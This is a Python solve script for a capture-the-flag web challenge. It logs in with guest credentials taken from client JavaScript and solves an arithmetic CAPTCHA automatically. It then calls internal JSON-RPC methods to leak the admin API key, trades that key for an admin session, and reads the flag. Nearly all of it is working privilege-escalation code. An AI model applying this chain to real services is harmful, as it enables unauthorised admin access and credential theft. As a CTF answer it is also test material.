#!/usr/bin/env python3
"""
TCS HackQuest 11 - Birth of an Admin (300)

Chain:
  1. Login as the guest account embedded in /js/app.js (ctfplayer@hq.com / welcome123).
  2. Read /api/docs -> the service discovery document is /_discovery.
  3. /_discovery is CAPTCHA-locked. Solve the arithmetic CAPTCHA, exchange it
     for an X-Discovery-Token, then read /_discovery.
  4. Use the guest session to call the internal JSON-RPC method
     admin.getUserDetails with userId=1 -> the admin API key.
  5. Exchange the API key with debug.getSessionToken -> an admin session token.
  6. GET /secrets with the admin token -> flag.

Usage:
    python3 solve.py
    python3 solve.py --save-dir artifacts/live
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

BASE = "http://challenge.tcshackquest.com:34912"
GUEST = {"email": "ctfplayer@hq.com", "password": "welcome123"}


def request(path, method="GET", data=None, headers=None):
    hdrs = {"User-Agent": "hackquest-solve/1.0"}
    if headers:
        hdrs.update(headers)
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        hdrs["Content-Type"] = "application/json"
    req = urllib.request.Request(BASE + path, data=body, headers=hdrs, method=method)
    try:
        with urllib.request.urlopen(req, timeout=20) as r:
            raw = r.read()
            return r.status, raw.decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def json_or_text(raw):
    try:
        return json.loads(raw)
    except Exception:
        return raw


def parse_captcha(svg):
    """Extract the arithmetic expression from the SVG text nodes."""
    texts = re.findall(r"<text[^>]*>(.*?)</text>", svg, re.S)
    expr = "".join(re.sub(r"<[^>]+>", "", t) for t in texts)
    expr = re.sub(r"\s+", " ", expr).strip()
    # Normalise the operator words; keep 0x prefixes intact.
    m = re.match(
        r"^\s*(0x[0-9a-f]+|\d+)\s*(\+|-|\*|xor|and|or)\s*(0x[0-9a-f]+|\d+)\s*=\s*\?\s*$",
        expr,
        re.I,
    )
    if not m:
        raise ValueError("unrecognised CAPTCHA expression: %r" % expr)
    a = int(m.group(1), 0)
    b = int(m.group(3), 0)
    op = m.group(2).lower()
    if op == "+":
        ans = a + b
    elif op == "-":
        ans = a - b
    elif op == "*":
        ans = a * b
    elif op == "xor":
        ans = a ^ b
    elif op == "and":
        ans = a & b
    elif op == "or":
        ans = a | b
    else:  # pragma: no cover
        raise ValueError("unsupported operator: %s" % op)
    return expr, ans


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--save-dir", help="save raw responses here")
    args = ap.parse_args()
    if args.save_dir:
        os.makedirs(args.save_dir, exist_ok=True)

    def save(name, raw):
        if args.save_dir:
            with open(os.path.join(args.save_dir, name), "w") as f:
                f.write(raw)

    # 1. guest login
    status, raw = request("/api/auth/login", "POST", GUEST)
    save("login.json", raw)
    login = json_or_text(raw)
    token = login["token"]
    print("[1] guest login: %s (user id %s, role %s)" % (status, login["user"]["id"], login["user"]["role"]))

    # 2. locked discovery
    status, raw = request("/_discovery", headers={"Authorization": "Bearer " + token})
    save("discovery_locked.json", raw)
    print("[2] /_discovery: %s (locked as expected)" % status)

    # 3. CAPTCHA -> discovery token
    status, raw = request("/_discovery/captcha", headers={"Authorization": "Bearer " + token})
    save("captcha.json", raw)
    captcha = json_or_text(raw)
    expr, answer = parse_captcha(captcha.get("imageRaw") or "")
    print("[3] CAPTCHA: %s = %s" % (expr, answer))
    status, raw = request(
        "/_discovery/captcha/verify",
        "POST",
        {"challengeId": captcha["challengeId"], "answer": answer},
        {"Authorization": "Bearer " + token},
    )
    save("captcha_verify.json", raw)
    verify = json_or_text(raw)
    discovery_token = verify["X-Discovery-Token"]
    print("[3] CAPTCHA accepted, discovery token valid for %ss" % verify.get("expiresIn"))

    # 4. discovery document
    status, raw = request(
        "/_discovery",
        headers={"Authorization": "Bearer " + token, "X-Discovery-Token": discovery_token},
    )
    save("discovery_unlocked.json", raw)
    print("[4] /_discovery unlocked: %s" % status)

    rpc_headers = {
        "Authorization": "Bearer " + token,
        "X-Discovery-Token": discovery_token,
    }

    def rpc(method, params, rid=1):
        return request(
            "/api/rpc",
            "POST",
            {"jsonrpc": "2.0", "method": method, "params": params, "id": rid},
            rpc_headers,
        )

    # 5. list methods
    status, raw = rpc("system.listAllMethods", {}, 1)
    save("rpc_list_all_methods.json", raw)
    methods = json_or_text(raw).get("result", {}).get("methods", {})
    print("[5] system.listAllMethods: %s methods; internal ones:" % len(methods))
    for name, info in methods.items():
        if info.get("_internal"):
            print("      %-28s requiresAdmin=%s" % (name, info.get("requiresAdmin")))

    # 6. admin user via the under-protected internal method
    status, raw = rpc("admin.getUserDetails", {"userId": 1}, 2)
    save("rpc_admin_user.json", raw)
    admin = json_or_text(raw)["result"]
    api_key = admin["apiKey"]
    print("[6] admin.getUserDetails(userId=1): %s" % admin.get("email"))
    print("      admin API key: %s" % api_key)

    # 7. exchange the admin API key for an admin session
    status, raw = rpc("debug.getSessionToken", {"apiKey": api_key}, 3)
    save("rpc_session_token.json", raw)
    session = json_or_text(raw)["result"]
    admin_token = session["sessionToken"]
    print("[7] debug.getSessionToken: role=%s userId=%s" % (session.get("role"), session.get("userId")))

    # 8. read the secret
    status, raw = request("/secrets", headers={"Authorization": "Bearer " + admin_token})
    save("secrets.html", raw)
    m = re.search(r"HQ11\{[^}]+\}", raw)
    print("[8] /secrets: %s" % status)
    print("FLAG:", m.group(0) if m else "not found")
    return 0 if m else 1


if __name__ == "__main__":
    sys.exit(main())
